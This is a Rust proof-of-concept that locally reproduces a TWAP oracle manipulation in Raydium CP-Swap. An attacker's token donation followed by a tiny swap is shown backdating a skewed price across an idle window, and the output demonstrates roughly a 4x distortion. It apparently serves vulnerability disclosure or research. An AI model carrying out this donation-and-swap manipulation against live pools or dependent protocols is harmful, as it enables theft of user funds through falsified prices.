// Self-contained reproducer of Raydium CP-Swap oracle TWAP "donation backdating".
// The update() function below is copied VERBATIM (logic-identical) from the deployed
// source: programs/cp-swap/src/states/oracle.rs (commit 3d69122, the build that
// matches on-chain CPMMoo8L3F4NbTegBCKVNunggL7H1ZpdTHKxQB5qKP1C).
//
// token_price_x32 is copied from states/pool.rs: price0 = reserve1 * 2^32 / reserve0.

const OBSERVATION_NUM: usize = 100;
const OBSERVATION_UPDATE_DURATION_DEFAULT: u64 = 15;
const Q32: u128 = (u32::MAX as u128) + 1;

#[derive(Clone, Copy, Default)]
struct Observation { block_timestamp: u64, cum0: u128, cum1: u128 }

struct ObservationState {
    initialized: bool,
    observation_index: u16,
    observations: [Observation; OBSERVATION_NUM],
    last_update_timestamp: u64,
}
impl ObservationState {
    fn new() -> Self { ObservationState{ initialized:false, observation_index:0,
        observations:[Observation::default(); OBSERVATION_NUM], last_update_timestamp:0 } }

    // ==== VERBATIM port of ObservationState::update (oracle.rs:78-141) ====
    fn update(&mut self, block_timestamp: u64, p0: u128, p1: u128) {
        let observation_index = self.observation_index;
        if !self.initialized {
            self.initialized = true;
            self.observations[observation_index as usize].block_timestamp = block_timestamp;
            self.observations[observation_index as usize].cum0 = 0;
            self.observations[observation_index as usize].cum1 = 0;
            self.last_update_timestamp = block_timestamp;
            return;
        }
        let last = self.observations[observation_index as usize];
        let next = if observation_index as usize == OBSERVATION_NUM - 1 { 0 } else { observation_index + 1 };
        if self.last_update_timestamp == 0 { self.last_update_timestamp = last.block_timestamp; }
        let time_since_last_observation = block_timestamp.saturating_sub(last.block_timestamp);
        let time_since_last_update = block_timestamp.saturating_sub(self.last_update_timestamp);
        if time_since_last_update == 0 || time_since_last_observation == 0 { return; }
        let d0 = p0.checked_mul(time_since_last_update as u128).unwrap();
        let d1 = p1.checked_mul(time_since_last_update as u128).unwrap();
        if time_since_last_observation < OBSERVATION_UPDATE_DURATION_DEFAULT {
            self.observations[observation_index as usize].cum0 = last.cum0.wrapping_add(d0);
            self.observations[observation_index as usize].cum1 = last.cum1.wrapping_add(d1);
        } else {
            self.observations[next as usize].block_timestamp = block_timestamp;
            self.observations[next as usize].cum0 = last.cum0.wrapping_add(d0);
            self.observations[next as usize].cum1 = last.cum1.wrapping_add(d1);
            self.observation_index = next;
        }
        self.last_update_timestamp = block_timestamp;
    }
    fn cur(&self) -> Observation { self.observations[self.observation_index as usize] }
}

// price0 = reserve1 * 2^32 / reserve0   (pool.rs::token_price_x32)
fn price0(r0: u128, r1: u128) -> u128 { r1 * Q32 / r0 }

fn q32_to_f(x: u128) -> f64 { (x as f64) / (Q32 as f64) }

fn main() {
    // A pool: 1,000 token0 and 1,000 token1 (same decimals) -> true price0 = 1.0
    let (r0, r1) = (1_000_000_000u128, 1_000_000_000u128); // 1e9 base units each
    let p_true = price0(r0, r1);

    // The pool is quiet (no swaps) for a long idle gap the attacker can pick.
    let gap: u64 = 3600; // 1 hour of no oracle writes
    let t0: u64 = 1_000_000;        // last oracle write
    let t_attack: u64 = t0 + gap;   // attacker acts here

    // Attacker donates token1 directly into the vault to 4x the spot price0,
    // i.e. reserve1 -> 4 * reserve1 (price0 = r1/r0). They can recover most of it
    // by arbitraging the pool back afterwards, so the real cost is ~swap fees.
    let r1_fake = r1 * 4;
    let p_fake = price0(r0, r1_fake);

    // ---- Honest baseline: a normal swap at t_attack with the TRUE price ----
    let mut honest = ObservationState::new();
    honest.update(t0, p_true, price0(r1, r0)); // initializes, cum=0
    // force first real slot so we have a clean "before" reading at t0+? ; do one write at t0 already done.
    let before = honest.cur();                   // (ts=t0, cum0=0)
    honest.update(t_attack, p_true, price0(r1, r0));
    let after_honest = honest.cur();

    // ---- Attack: donation skews spot to p_fake, then a 1-unit swap writes it ----
    let mut attacked = ObservationState::new();
    attacked.update(t0, p_true, price0(r1, r0));  // same history
    let before_a = attacked.cur();
    // the swap reads the POST-donation vault balances, so the fed price is p_fake
    attacked.update(t_attack, p_fake, price0(r1_fake, r0));
    let after_attack = attacked.cur();

    // Downstream TWAP over [t0, t_attack] = (cum_after - cum_before)/(t_attack - t0)
    let twap_honest = (after_honest.cum0 - before.cum0) / (gap as u128);
    let twap_attack = (after_attack.cum0 - before_a.cum0) / (gap as u128);

    println!("true spot price0           = {:.4}", q32_to_f(p_true));
    println!("donation-skewed spot price0= {:.4}", q32_to_f(p_fake));
    println!("idle gap (s)               = {}", gap);
    println!();
    println!("Honest cum0 delta over gap = {}", after_honest.cum0 - before.cum0);
    println!("Attack cum0 delta over gap = {}", after_attack.cum0 - before_a.cum0);
    println!();
    println!("Downstream TWAP(price0) honest = {:.4}", q32_to_f(twap_honest));
    println!("Downstream TWAP(price0) attack = {:.4}", q32_to_f(twap_attack));
    println!();
    let drag = q32_to_f(twap_attack) / q32_to_f(twap_honest);
    println!("=> a single (donate + 1-unit swap) tx makes the TWAP over the WHOLE");
    println!("   {}-second window read {:.2}x the real price. The manipulated spot", gap, drag);
    println!("   price was BACKDATED across the entire idle gap (UniV2 would only");
    println!("   apply it going forward, from t_attack onward).");

    // Sanity: the recorded cumulative delta equals p_fake * gap exactly (backdating).
    assert_eq!(after_attack.cum0 - before_a.cum0, p_fake * gap as u128);
    assert_eq!(after_honest.cum0 - before.cum0, p_true * gap as u128);
    println!("\nASSERTS PASS: attack cum delta == p_fake*gap ; honest == p_true*gap");
}
